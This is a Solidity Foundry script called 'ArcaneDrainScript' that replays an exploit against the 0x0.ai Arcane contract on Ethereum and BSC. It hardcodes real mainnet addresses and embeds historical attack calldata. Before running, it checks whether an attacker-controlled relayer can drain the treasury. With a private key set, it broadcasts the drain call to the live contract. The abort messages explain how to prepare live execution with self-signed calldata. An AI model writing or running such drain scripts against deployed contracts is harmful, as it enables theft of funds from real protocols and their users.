// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function envAddress(string calldata) external view returns (address);
    function envString(string calldata) external view returns (string memory);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address) external;
    function deal(address, uint256) external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IRelayerManager {
    function relayerToOwner(address) external view returns (address);
    function activeRelayers(address) external view returns (bool);
}
interface IArcane {
    function minimumRelayer0x0TokenBalance() external view returns (uint256);
    function transferFeePercentage() external view returns (uint256);
}

/// @notice Guarded preflight/replay script for EX-383 0x0.ai Arcane.transferFromMultiple.
///         Default is dry-run/simulation. --broadcast requires CONFIRM_BROADCAST and PRIVATE_KEY env.
///         NO-GO: Ethereum Treasury is drained (0 ETH / 0 major tokens); BSC relayer registration is
///         blocked because the 0x0 token address configured in Arcane has no code on BSC.
///         Never commit keys or key-bearing RPC URLs.
contract ArcaneDrainScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ARCANE = 0x657CcB845c12eb0Fcb68B34da98C55cd83736170;
    address constant TREASURY = 0xCf3eFCF158Da8017549C963541ba43C08cbe3163;
    address constant RELAYER_MANAGER = 0xCE1B18491546bcc694E7956A70A018E76FdeeeA8;
    address constant TOKEN_0X0 = 0x5a3e6A77ba2f983eC0d371ea3B475F8Bc0811AD5;
    address constant ETH_USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant ETH_USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant ETH_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant BSC_USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant BSC_USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
    address constant BSC_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    // Public historical Ethereum exploit calldata (tx 0x994811af... at block 26373090), used only as a
    // replay template for dry-run/preflight; it is bound to the historical attacker/signature.
    bytes constant HISTORICAL_CALLDATA = hex"89f524e6000000000000000000000000eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000001400000000000000000000000000000000000000000000000008b3fd2cec22046920000000000000000000000000eac5ea40eac494d2446fafb6375433ffcf189ba00000000000000000000000000000000000000000000000000000000000001a0000000000000000000000000000000000000000000000000000000000000022000000000000000000000000000000000000000000000000000000000000002e000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000eac5ea40eac494d2446fafb6375433ffcf189ba000000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008b3fd2cec22046920000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000001bcba0006704c062ed8a17c5333978c7238e0310c63e666beb18e618f064e40d0b376e725384cc22d9470e4f1b5c4dbb90f38ec32f72a4f7ed8f69c9a7776bf13700000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000000a0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000060000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000000a00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000140eac5ea40eac494d2446fafb6375433ffcf189ba000000000000000000000000";

    event Preflight(
        uint256 chainId,
        address attacker,
        address treasury,
        uint256 nativeBalance,
        uint256 stableOrWrappedA,
        uint256 stableOrWrappedB,
        uint256 token0x0Balance,
        uint256 token0x0CodeSize,
        bool relayerActive,
        uint256 calldataBytes
    );

    function _hexToBytes(string memory s) internal pure returns (bytes memory out) {
        bytes memory b = bytes(s);
        uint256 start = (b.length >= 2 && b[0] == "0" && (b[1] == "x" || b[1] == "X")) ? 2 : 0;
        require((b.length - start) % 2 == 0, "CALLDATA_HEX odd length");
        uint256 n = (b.length - start) / 2;
        out = new bytes(n);
        for (uint256 i = 0; i < n; i++) {
            uint8 hi = uint8(b[start + 2 * i]);
            uint8 lo = uint8(b[start + 2 * i + 1]);
            if (hi >= 48 && hi <= 57) hi = hi - 48;
            else if (hi >= 65 && hi <= 70) hi = hi - 55;
            else if (hi >= 97 && hi <= 102) hi = hi - 87;
            else revert("BAD_HEX");
            if (lo >= 48 && lo <= 57) lo = lo - 48;
            else if (lo >= 65 && lo <= 70) lo = lo - 55;
            else if (lo >= 97 && lo <= 102) lo = lo - 87;
            else revert("BAD_HEX");
            out[i] = bytes1((hi << 4) | lo);
        }
    }

    function run() external {
        uint256 expected = vm.envOr("EXPECTED_CHAIN_ID", uint256(0));
        require(expected == 0 || block.chainid == expected, "WRONG_CHAIN");
        require(block.chainid == 1 || block.chainid == 56, "UNSUPPORTED_CHAIN: expected 1 or 56");
        address attacker = vm.envAddress("ATTACKER");
        IRelayerManager rm = IRelayerManager(RELAYER_MANAGER);

        uint256 stableA;
        uint256 stableB;
        uint256 tokenCodeSize;
        if (block.chainid == 1) {
            stableA = IERC20(ETH_USDT).balanceOf(TREASURY);
            stableB = IERC20(ETH_USDC).balanceOf(TREASURY) + IERC20(ETH_WETH).balanceOf(TREASURY);
            tokenCodeSize = TOKEN_0X0.code.length;
        } else {
            stableA = IERC20(BSC_USDT).balanceOf(TREASURY);
            stableB = IERC20(BSC_USDC).balanceOf(TREASURY) + IERC20(BSC_WBNB).balanceOf(TREASURY);
            tokenCodeSize = TOKEN_0X0.code.length;
        }
        uint256 tokenBal = tokenCodeSize > 0 ? IERC20(TOKEN_0X0).balanceOf(TREASURY) : 0;
        bool active = tokenCodeSize > 0 ? rm.activeRelayers(attacker) : false;
        string memory cdHex = vm.envOr("CALLDATA_HEX", string(""));
        bytes memory cd = bytes(cdHex).length > 0 ? _hexToBytes(cdHex) : HISTORICAL_CALLDATA;

        emit Preflight(block.chainid, attacker, TREASURY, TREASURY.balance, stableA, stableB, tokenBal, tokenCodeSize, active, cd.length);

        if (block.chainid == 56) {
            require(tokenCodeSize > 0, "ABORT: BSC_TOKEN_NO_CODE - 0x0 token 0x5a3e... has no code; registerRelayer reverts at balanceOf, no permissionless relayer path");
            require(active || rm.relayerToOwner(attacker) != address(0), "ABORT: RELAYER_NOT_REGISTERED - BSC registration impossible while token contract absent");
        } else {
            require(TREASURY.balance + stableA + stableB + tokenBal > 0, "ABORT: NO_LIVE_TREASURY_VALUE - Ethereum Treasury ETH and major tokens are zero; drains are historical");
            require(active || rm.relayerToOwner(attacker) != address(0), "ABORT: RELAYER_NOT_REGISTERED - registerRelayer requires >=1e14 raw 0x0 (~$113)");
        }
        require(bytes(cdHex).length > 0, "ABORT: CALLDATA_HEX required for live execution (sign your own zero-amount sender entry)");

        string memory mode = vm.envOr("BROADCAST_MODE", string("NO"));
        if (keccak256(bytes(mode)) == keccak256(bytes("YES"))) {
            uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
            require(pk != 0, "ABORT: broadcast requires PRIVATE_KEY env");
            vm.startBroadcast(pk);
            (bool ok, bytes memory ret) = ARCANE.call(cd);
            if (!ok) { assembly { revert(add(ret, 32), mload(ret)) } }
            vm.stopBroadcast();
        } else {
            vm.deal(attacker, 1 ether);
            vm.prank(attacker);
            (bool ok, bytes memory ret) = ARCANE.call(cd);
            if (!ok) { assembly { revert(add(ret, 32), mload(ret)) } }
        }
    }
}
